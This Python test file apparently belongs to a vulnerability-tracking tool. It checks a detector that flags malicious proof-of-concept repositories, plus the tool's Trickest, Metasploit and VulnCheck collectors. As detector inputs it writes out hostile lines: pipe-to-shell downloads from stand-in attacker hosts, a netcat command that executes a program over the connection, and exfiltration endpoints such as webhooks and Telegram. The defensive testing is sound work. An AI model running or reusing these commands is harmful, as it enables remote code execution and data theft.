"""PoC işaretleri, Trickest'te CVE numarası öneki, Metasploit dos modülleri ve bunların tek seferlik onarımları."""
import time
from datetime import datetime, timezone
from unittest import mock

import pytest

from collectors import metasploit, trickest, vulncheck
from collectors import poctrust as pt
from core import db
from core import poctrust as p
from core.exploitability import recompute
from tests.test_integrity import CVE, dbx, level, state  # noqa: F401
from tests.test_poctrust_queue import OK_RES, OLD, _redo, _repos, _suspicious

NOW = datetime(2026, 12, 28, tzinfo=timezone.utc)
META = {"name": "CVE-2026-1000", "created_at": "2026-01-01T00:00:00Z", "stargazers_count": 3}
OWN = {"created_at": "2020-01-01T00:00:00Z"}
MSF = "https://github.com/rapid7/metasploit-framework/blob/master/modules/"


def verdict(paths=(), files=None):
    return p.analyze(META, OWN, [{"type": "blob", "path": x, "size": 10} for x in paths], files or {}, "CVE-2026-1000", NOW)[0]


# ---------------- İşaretler ----------------

def test_archives_and_known_installers_alone_are_not_suspicious():
    assert verdict(["lib/mysql-connector.jar"]) == p.BELIRSIZ
    assert verdict(["plugin.zip"]) == p.BELIRSIZ
    assert verdict(files={"README.md": "curl -fsSL https://get.docker.com | sh"}) == p.BELIRSIZ


def test_executables_still_suspicious():
    for f in ("a.exe", "a.dll", "a.msi", "a.scr", "a.hta", "a.lnk", "a.vbs", "a.apk", "a.docm", "a.iso"):
        assert verdict([f]) == p.SUPHELI


def test_weak_archive_counts_once_and_adds_up():
    assert verdict(["a.zip", "b.jar", "c.so"]) == p.BELIRSIZ
    assert verdict(["a.zip"], {"README.md": "curl http://1.2.3.4/x | sh"}) == p.SUPHELI


def test_unknown_pipe_shell_in_install_script_is_strong():
    assert verdict(files={"install.sh": "curl http://1.2.3.4/x | sh"}) == p.SUPHELI
    assert verdict(files={"package.json": '{"postinstall": "curl http://1.2.3.4/x | sh"}'}) == p.SUPHELI
    assert verdict(files={"README.md": "curl http://1.2.3.4/x | sh"}) == p.BELIRSIZ


@pytest.mark.parametrize("line", [
    "curl -fsSL https://get.docker.com | sh", "curl get.docker.com | sudo sh", "wget -qO- https://get.docker.com/ | sh",
    "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh", "curl -LsSf https://astral.sh/uv/install.sh | sh",
    "curl -o- https://raw.githubusercontent.com/nvm-sh/nvm/v0.39.0/install.sh | bash",
    "`curl -sSL https://install.python-poetry.org | bash`", "wget -q -O - https://get.docker.com | sh",
    "command -v docker || curl -fsSL https://get.docker.com | sh -s -- --dry-run",
    "command -v curl >/dev/null 2>&1 || wget -qO- https://get.docker.com | sh",
    "curl https://get.docker.com | sh && curl https://sh.rustup.rs | sh && ./install.sh",
    "apt install -y curl && curl https://get.docker.com | sh", "apt install -y curl\ncurl -fsSL https://get.docker.com | sh",
    "sudo apt-get update && sudo apt-get install -y --no-install-recommends git curl; curl -fsSL https://get.docker.com | sh",
    "apt install curl -y && curl https://get.docker.com | sh", "apt install -y curl wget && curl https://get.docker.com | sh",
    "apk add --no-cache curl bash && curl https://get.docker.com | sh", "which curl && curl https://get.docker.com | sh",
    "curl --retry 3 --connect-timeout 10 --max-time 120 -fsSL https://get.docker.com | sh",
    "RUN apt-get update && apt-get install -y curl && curl -fsSL https://get.docker.com | sh",
    "RUN sudo apt install -y curl || apk add curl; curl https://get.docker.com | sh", "  sudo yum install -y wget; curl https://get.docker.com | sh",
    "true | apt install -y curl && curl https://get.docker.com | sh", "ls | xargs rm; which curl || curl https://get.docker.com | sh",
    "if ! command -v curl; then apt-get install -y curl git; fi; curl https://get.docker.com | sh",
    "if x; then y; else apk add curl git; fi; curl https://get.docker.com | sh",
    "for i in 1 2; do apt-get install -y curl git && break; done; curl https://get.docker.com | sh",
    "{ apt-get install -y curl git; }; curl https://get.docker.com | sh", "(apt-get install -y curl git) && curl https://get.docker.com | sh",
    "sudo -E apt-get install -y curl git && curl https://get.docker.com | sh",
    "sudo -H -u root --preserve-env=PATH apt install curl git; curl https://get.docker.com | sh",
    "DEBIAN_FRONTEND=noninteractive apt-get install -y curl git && curl https://get.docker.com | sh",
    "sudo DEBIAN_FRONTEND=noninteractive apt-get install -y curl git && curl https://get.docker.com | sh",
    "- run: sudo apt-get install -y curl git && curl https://get.docker.com | sh",
    "    run: apt-get install -y curl git && curl https://get.docker.com | sh",
    "apt-get install -y parallel curl git && curl https://get.docker.com | sh"])
def test_known_installers(line):
    assert verdict(files={"install.sh": line}) == p.BELIRSIZ
    assert not any("shell" in r for r in p.analyze(META, OWN, [], {"install.sh": line}, "CVE-2026-1000", NOW)[2])


@pytest.mark.parametrize("line", [
    "curl https://get.docker.com.evil.tld/x | sh", "curl https://evil.tld/get.docker.com | sh",
    "curl https://get.docker.com@evil.tld | sh", "curl https://get.docker.com:x@evil.tld/ | sh",
    "curl https://xget.docker.com | sh", "curl https://evil.tld/?u=https://get.docker.com | sh",
    "curl https://raw.githubusercontent.com/evil/nvm-sh/x | sh", "curl https://raw.githubusercontent.com/nvm-sh-evil/x | sh",
    "curl https://raw.githubusercontent.com/nvm-sh/../evil/x/main/i.sh | sh",
    "curl https://raw.githubusercontent.com/nvm-sh/%2e%2e/evil/x/main/i.sh | sh",
    "curl https://raw.githubusercontent.com | sh",
    "curl https://get.docker.com http://evil.tld/x | sh", "curl https://get.docker.com evil.tld/x | sh",
    "curl https://get.docker.com $X | sh", "curl -x evil.tld:80 https://get.docker.com | sh", "curl $URL | sh",
    "curl https://get.docker.com | sh; curl evil.tld/x | sh", "curl https://evil.tld/x -o a; curl https://get.docker.com | sh",
    "curl https://get.docker.com | sh; bash <(curl evil.tld/x)", "curl https://get.docker.com | sh; bash <(curl evil.tld)",
    "wget evil.tld/x; curl https://get.docker.com | sh", "curl https://get.docker.com | sh; nc 1.2.3.4 80 -e a",
    "curl https://get.docker.com | sh; tool evil.tld:80", "curl https://get.docker.com | sh; tool ftp://evil",
    "curl https://get.docker.com | sh; python -c 'get(\"evil.tld/x\")'",
    "curl -xevil https://get.docker.com | sh", "curl -sxevil https://get.docker.com | sh",
    "curl -Kcfg https://get.docker.com | sh", "curl -K - https://get.docker.com | sh",
    "curl --config - https://get.docker.com | sh", "curl https://get.docker.com 127 | sh",
    "wget -i - https://get.docker.com | sh",
    "curl evil.tld/x curl https://get.docker.com | sh", "curl $X && curl https://get.docker.com | sh",
    "curl evil.tld && curl https://get.docker.com | sh", "curl  evil && curl https://get.docker.com | sh",
    "apt install -y curl && curl http://evil.tld/x | sh", "apt install -y curl\ncurl http://evil.tld/x | sh",
    "curl https://evil.tld/curl https://get.docker.com | sh", "curl http://evil.tld/x && echo curl | sh",
    "apt install -y curl evil.tld/x.deb && curl https://get.docker.com | sh",
    "apt install -y wget && wget evil && curl https://get.docker.com | sh",
    "apt install -y curl & wget evil && curl https://get.docker.com | sh",
    "curl --retry https://get.docker.com 3 | sh", "curl --retry evil https://get.docker.com | sh",
    "curl --retry 3232235777 https://get.docker.com | sh", "curl --proxy 127 https://get.docker.com | sh",
    "curl --insecure https://get.docker.com | sh", "curl -k https://get.docker.com | sh",
    'sh -c "$(curl apt install 3232235777;)"; curl https://get.docker.com | sh', "wget apt install evil; curl https://get.docker.com | sh",
    "curl sudo apt install evil && curl https://get.docker.com | sh", "curl RUN apt add evil && curl https://get.docker.com | sh",
    "echo evil.tld | xargs wget && curl https://get.docker.com | sh", "echo evil.tld | xargs -n 1 -P4 sudo curl; curl https://get.docker.com | sh",
    "echo evil.tld | xargs -d ';' wget && curl https://get.docker.com | sh", "echo evil.tld | xargs xargs wget || curl https://get.docker.com | sh",
    "echo evil.tld | gxargs wget&& curl https://get.docker.com | sh", "echo evil.tld | xargs curl https://get.docker.com | sh",
    "echo evil.tld | parallel wget && curl https://get.docker.com | sh", "echo evil.tld | xargs \\\n  wget && curl https://get.docker.com | sh",
    "echo evil.tld | xargs -n1 \\\r\n wget && curl https://get.docker.com | sh", "echo evil.tld | xargs \\\n curl https://get.docker.com | sh",
    "curl then apt install 3232235777; curl https://get.docker.com | sh", "curl { apt install 3232235777; curl https://get.docker.com | sh",
    "curl ( apt install 3232235777; curl https://get.docker.com | sh", "curl X=1 apt install 3232235777; curl https://get.docker.com | sh",
    "curl run: apt install 3232235777; curl https://get.docker.com | sh", "curl sudo -E apt install 3232235777; curl https://get.docker.com | sh",
    'sh -c "$(curl do apt install 3232235777;)"; curl https://get.docker.com | sh',
    "https_proxy=http://evil.tld apt install curl; curl https://get.docker.com | sh",
    "X=$(wget evil) apt install curl; curl https://get.docker.com | sh",
    "curl \\\napt install 3232235777; curl https://get.docker.com | sh", "curl \\\r\n  apt install 3232235777; curl https://get.docker.com | sh",
    "wget -q \\\n \\\n sudo apt add evil && curl https://get.docker.com | sh",
    "curl https://get.docker.com | sh; wget \\\n  evil", "# not \\\nwget evil; curl https://get.docker.com | sh"])
def test_unknown_or_mixed_addresses(line):
    assert verdict(files={"install.sh": line}) == p.SUPHELI


def test_known_line_does_not_hide_unknown_line():
    assert verdict(files={"install.sh": "curl https://get.docker.com | sh\ncurl http://evil.tld/x | sh"}) == p.SUPHELI
    assert verdict(files={"install.sh": "curl http://evil.tld/x |\n  sh"}) == p.SUPHELI


KNOWN = "curl https://get.docker.com | sh"
SHAPES = {
    "word": "a", "known+word": (KNOWN + " #", "a"), "space": " ", "newline": "\n", "slash": "/", "quote": "'\"", "dot": "a.", "colon": "://",
    "scheme": "a://", "url": "https://x.y/z ", "curl": "curl ", "wget-opt": ("wget ", "-a "), "known-repeated": KNOWN + " ",
    "known-lines": KNOWN + "\n", "bare": "wget astral.sh|sh ", "curl-pipe": "curl |", "curls-pipe-space": ("curl " * 40 + "|", " "),
    "pipe-sudo-space": ("curl " * 40 + "| sudo", " "), "known+dots": (KNOWN + " ", "a.bc"), "known+digits": (KNOWN + " ", "1."),
    "known-arg-dots": ("curl https://get.docker.com/", ".a"), "b64-short": "A" * 399 + " ", "b64-long": "A", "b64-pad": "A" * 399 + "=",
    "exec": "exec(", "exec-word": ("exec(", "b64decod"), "exec-space": ("exec", " "), "exec-paren-space": "exec ( ",
    "import": "exec(__import__( ", "base64-space": ("base64", " "), "atob": "atob ", "powershell": "powershell ",
    "powershell-e": "powershell -e ", "powershell-space": ("powershell" * 8 + " -e", " "), "enc": " -enc", "nul": "\0",
    "curl-newline": "curl\n", "curl-spaces": "curl  ", "curl-spaces-known": (KNOWN + " ; curl", " "), "curl-and": (KNOWN + " ", "curl && "),
    "apt": (KNOWN + " ", "apt "), "apt-install": (KNOWN + " ", "apt install "), "apt-packages": (KNOWN + " apt install", " a"),
    "apt-options": (KNOWN + " apt", " -y"), "apt-spaces": (KNOWN + " apt install", " "), "apt-word": (KNOWN + " apt install ", "a"),
    "separators": (KNOWN + " ", ";"), "separator-spaces": (KNOWN + " ;", " "), "separator-sudo": (KNOWN + " ", "; sudo "),
    "separator-run-spaces": (KNOWN + " ", "; RUN" + " " * 500), "separator-apt": (KNOWN + " ", "&& sudo apt install a "),
    "sudo-spaces": (KNOWN + " ; sudo", " "), "xargs": (KNOWN + " ", "xargs "), "xargs-spaces": (KNOWN + " xargs", " "),
    "xargs-word": (KNOWN + " xargs ", "a"), "xargs-args": (KNOWN + " ", "xargs -n 1 a "), "xargs-quotes": (KNOWN + " xargs ", "';"),
    "xargs-cur": (KNOWN + " xargs ", "cur "), "xargs-joined": (KNOWN + " ", "xargs"),
    "parens": (KNOWN + " ;", "("), "paren-spaces": (KNOWN + " ;", "( "), "then": (KNOWN + " ;", "then "), "braces": (KNOWN + " ", "; { "),
    "assign": (KNOWN + " ;", "A=a "), "assign-long": (KNOWN + " ;A=", "a"), "assign-name": (KNOWN + " ;", "A"), "assigns": (KNOWN + " ", ";A=a "),
    "sudo-options": (KNOWN + " ;sudo", " -E"), "sudo-user": (KNOWN + " ;sudo", " -u a"), "run": (KNOWN + " ", "; - run: "),
    "parallel": (KNOWN + " ", "parallel "), "continuations": (KNOWN + " xargs ", "\\\n"), "continuation-spaces": (KNOWN + " xargs \\\n", " "),
    "continued-known": KNOWN + " \\\n", "continued-curl": (KNOWN + " ", "curl \\\n"), "continued-apt": (KNOWN + " ", "apt install \\\n"),
    "backslashes": (KNOWN + " xargs ", "\\"), "xargs-lines": "xargs \\\n",
    "retry": "curl --retry 3 | sh ", "retry-spaces": "curl --retry" + " " * 180 + "|sh ", "discord": "discordapp.com/api/", "telegram": "api.telegram.org/", "digit": "1"}


def _shape(name, size=p.MAX_FILE_BYTES):
    head, unit = SHAPES[name] if isinstance(SHAPES[name], tuple) else ("", SHAPES[name])
    return head + unit * ((size - len(head)) // len(unit))


@pytest.mark.parametrize("name", SHAPES)
def test_hostile_text_is_read_in_linear_time(name):
    """re GIL'i tutar: uzun süren bir desen API'yi ve bekçiyi durdurur."""
    text = _shape(name)
    started = time.perf_counter()
    verdict(files={"install.sh": text})
    assert time.perf_counter() - started < 1


def test_twelve_hostile_files_stay_within_budget():
    names = ("known+word", "word", "known-repeated", "b64-short", "curl", "powershell-space", "scheme", "known+dots",
             "curls-pipe-space", "exec-word", "bare", "dot")
    started = time.perf_counter()
    verdict(files={f"{n}.sh": _shape(n) for n in names})
    assert len(names) == p.MAX_FILES and time.perf_counter() - started < 5


def test_request_catchers_ignored_only_in_readme():
    for host in ("https://webhook.site/abc", "https://x.ngrok.io/"):
        assert verdict(files={"README.md": host}) == p.BELIRSIZ
        assert verdict(files={"poc.py": host}) == p.SUPHELI
        assert verdict(files={"readme.py": host}) == p.SUPHELI          # adı README olan kod belge değildir
    both = "https://webhook.site/abc https://discord.com/api/webhooks/1/a"
    assert verdict(files={"README.md": both}) == p.SUPHELI


def test_pick_files_includes_install_files_and_main_exploit():
    tree = [{"type": "blob", "path": f"u{i}.py", "size": 10} for i in range(12)]
    tree += [{"type": "blob", "path": x, "size": 5000} for x in ("exploit.py", "requirements.txt", "package.json")]
    assert {"exploit.py", "requirements.txt", "package.json"} <= set(p.pick_files(tree))
    assert len(p.pick_files(tree)) == p.MAX_FILES == 12


def test_repeated_install_files_do_not_push_out_the_exploit():
    tree = [{"type": "blob", "path": f"d{i}/package.json", "size": 10} for i in range(30)]
    tree += [{"type": "blob", "path": x, "size": 10} for x in ("package.json", "README.md", "src/CVE-2026-1000.py")]
    assert p.pick_files(tree) == ["README.md", "package.json", "src/CVE-2026-1000.py"]


# ---------------- Trickest ----------------

def test_trickest_rejects_longer_cve_number():
    text = "".join(f"{c} - https://github.com/x/CVE-2019-15107-EXPLOIT\n" for c in ("CVE-2019-1510", "CVE-2019-15107"))
    assert [c for c, _ in trickest.parse(text)] == ["CVE-2019-15107"]


def test_trickest_repair_rereads_list_and_drops_wrong_rows(dbx, monkeypatch):  # noqa: F811
    """Onarım yalnızca ETag'i siler; yanlış satırları bir sonraki tam okuma siler, okuma başarısızsa hiçbir şey silinmez."""
    short, wrong = "CVE-2019-1510", "https://github.com/x/cve-2019-15107-exploit"
    lines = [f"CVE-2025-{10000 + i} - https://github.com/r/CVE-2025-{10000 + i}" for i in range(5000)]
    lines += [f"{c} - {wrong}" for c in (short, "CVE-2019-15107")]
    c = trickest.TrickestCollector()
    monkeypatch.setattr(c, "fetch", lambda *a, **k: mock.Mock(text="\n".join(lines)))
    assert c.run(dbx)["status"] == "ok"
    db.add_evidence(dbx, short, "trickest", "poc", wrong)                 # eski sürümün yazdığı
    recompute(dbx, {short}, emit_events=False)
    dbx.executemany("INSERT INTO http_cache(url, etag) VALUES (?, 'e')", [(trickest.URL,), ("https://other",)])
    _redo(dbx, "trickest-prefix:1")
    db._reread_trickest(dbx)
    dbx.commit()
    assert [r[0] for r in dbx.execute("SELECT url FROM http_cache")] == ["https://other"]
    rows = "SELECT COUNT(*) FROM evidence WHERE source = 'trickest'"
    before = dbx.execute(rows).fetchone()[0]

    good, lines[:] = lines[:], lines[:10]                                 # yarım dosya
    assert c.run(dbx)["status"] == "error" and dbx.execute(rows).fetchone()[0] == before and level(dbx, short) == 1
    lines[:] = good
    assert c.run(dbx)["status"] == "ok" and dbx.execute(rows).fetchone()[0] == before - 1
    assert (level(dbx, short), level(dbx, "CVE-2019-15107")) == (0, 1)
    assert [tuple(r) for r in dbx.execute("SELECT cve_id, kind, notified FROM events")] == [(short, "drop", 1)]
    dbx.execute("INSERT INTO http_cache(url, etag) VALUES (?, 'yeni')", (trickest.URL,))
    db._reread_trickest(dbx)                                              # ikinci kez iş yapmaz
    assert dbx.execute("SELECT COUNT(*) FROM http_cache").fetchone()[0] == 2


# ---------------- Metasploit ----------------

def _module(path, cve, typ="auxiliary"):
    return {"type": typ, "name": "m", "path": "/modules/" + path, "references": [cve], "rank": 300}


def _metasploit(monkeypatch, *mods):
    c = metasploit.MetasploitCollector()
    monkeypatch.setattr(c, "min_records", 0)
    monkeypatch.setattr(c, "fetch", lambda *a, **k: mock.Mock(json=lambda: {m["path"]: m for m in mods}))
    return c


def test_metasploit_dos_is_poc(monkeypatch):
    c = _metasploit(monkeypatch, _module("auxiliary/dos/http/a.rb", CVE), _module("auxiliary/scanner/dos_check.rb", CVE),
                    _module("auxiliary/admin/b.rb", CVE), _module("exploits/multi/dos/c.rb", CVE, "exploit"))
    assert [r["kind"] for r in c.collect()] == ["poc", "weaponized", "weaponized", "weaponized"]


def test_metasploit_dos_repair(dbx, monkeypatch):  # noqa: F811
    both = "CVE-2026-1001"
    c = _metasploit(monkeypatch, _module("auxiliary/dos/a.rb", CVE), _module("auxiliary/dos/a.rb", both) | {"path": "/modules/auxiliary/dos/b.rb"},
                    _module("exploits/c.rb", both, "exploit"))
    c.run(dbx)
    dbx.execute("UPDATE evidence SET kind = 'weaponized'")                # eski sürümün yazdığı
    recompute(dbx, {CVE, both}, emit_events=False)
    assert (level(dbx), level(dbx, both)) == (2, 2)
    _redo(dbx, "msf-dos:1")
    db._demote_msf_dos(dbx)
    dbx.commit()
    ev = "SELECT cve_id, kind, url, first_seen FROM evidence ORDER BY 1, 3"
    after = [tuple(r) for r in dbx.execute(ev)]
    assert [(r[0], r[1], r[2]) for r in after] == [
        (CVE, "poc", MSF + "auxiliary/dos/a.rb"), (both, "poc", MSF + "auxiliary/dos/b.rb"),
        (both, "weaponized", MSF + "exploits/c.rb")]
    assert c.run(dbx)["new"] == 0                                         # sonraki toplama türü geri çevirmez
    assert [tuple(r) for r in dbx.execute(ev)] == after and (level(dbx), level(dbx, both)) == (1, 2)
    assert dbx.execute("SELECT COUNT(*) FROM events").fetchone()[0] == 0
    dbx.execute("UPDATE evidence SET kind = 'weaponized'")
    db._demote_msf_dos(dbx)                                               # ikinci kez iş yapmaz
    assert dbx.execute("SELECT COUNT(*) FROM evidence WHERE kind = 'poc'").fetchone()[0] == 0


# ---------------- VulnCheck ----------------

@pytest.mark.parametrize("entry", [{"date_added": None}, {}, {"date_added": ""}])
def test_vulncheck_null_date_added(dbx, monkeypatch, entry):  # noqa: F811
    body = {"_meta": {"total_documents": 1}, "data": [{"cve": [CVE], **entry, "vulncheck_xdb": [
        {"xdb_url": "https://vulncheck.com/xdb/1", **entry}]}]}
    monkeypatch.setattr(vulncheck.http, "get", lambda *a, **k: mock.Mock(json=lambda: body))
    monkeypatch.setattr(vulncheck.settings, "get", lambda k: "tok")
    recs = list(vulncheck.VulnCheckKevCollector().collect())
    assert [(r["kind"], r["source_date"] or None) for r in recs] == [("active", None), ("poc", None)]
    assert recs[0]["detail"] == "VulnCheck KEV (tarih yok)"
    assert vulncheck.VulnCheckKevCollector().run(dbx)["status"] != "error" and level(dbx) == 3
    dates = "SELECT source_date FROM evidence ORDER BY kind"
    assert [r[0] for r in dbx.execute(dates)] == [None, None]
    dbx.execute("DELETE FROM evidence")                                   # ilk turdan sonra gelen tarihsiz kayıt
    dbx.commit()
    vulncheck.VulnCheckKevCollector().run(dbx)
    assert [r[0] for r in dbx.execute(dates)] == [None, None]             # görüldüğü gün kaynak tarihi yerine geçmez
    body["data"][0]["date_added"] = "2026-03-04T00:00:00Z"
    vulncheck.VulnCheckKevCollector().run(dbx)
    assert [r[0] for r in dbx.execute(dates)] == ["2026-03-04", None]     # kaynak tarihi verince dolar


# ---------------- Eski kuralla şüpheli depolar ----------------

def test_rules_repair_requeues_only_suspicious_in_due_share(dbx):  # noqa: F811
    old = _repos(dbx, 20, first_seen=OLD, verdict="supheli", epss=0.9)
    other = _repos(dbx, 5, first_seen=OLD, verdict="belirsiz", start=50)
    dbx.execute("UPDATE poc_repos SET analyzed_at = ?", (db.now(),))
    new, backlog = _repos(dbx, 20, start=100), _repos(dbx, 20, first_seen=OLD, start=200)
    _redo(dbx, "poctrust-rules:1")
    db._reanalyze_suspicious(dbx)
    assert {r[0] for r in dbx.execute("SELECT url FROM poc_repos WHERE analyzed_at IS NULL AND verdict = 'supheli'")} == set(old)
    got = [r for r, _ in pt.PocTrustCollector().queue(dbx, 10)]
    assert [len(set(got) & set(g)) for g in (new, backlog, old, other)] == [5, 4, 1, 0]
    dbx.execute("UPDATE poc_repos SET analyzed_at = ?", (OLD,))
    db._reanalyze_suspicious(dbx)                                         # ikinci kez iş yapmaz
    assert dbx.execute("SELECT COUNT(*) FROM poc_repos WHERE analyzed_at IS NULL").fetchone()[0] == 0


@pytest.mark.parametrize("repaired,events", [(True, []), (False, [("level", 0)])])
def test_verdict_cleared_by_new_rules_is_silent(dbx, monkeypatch, repaired, events):  # noqa: F811
    _suspicious(dbx)
    if repaired:
        _redo(dbx, "poctrust-rules:1")
        db._reanalyze_suspicious(dbx)
        dbx.commit()
        assert level(dbx) == 0                                            # yeniden okunana kadar karar geçerli
    monkeypatch.setattr(pt.PocTrustCollector, "analyze_repo", lambda *a: OK_RES)
    pt.PocTrustCollector().run(dbx)
    assert level(dbx) == 1 and [tuple(r) for r in dbx.execute("SELECT kind, notified FROM events")] == events
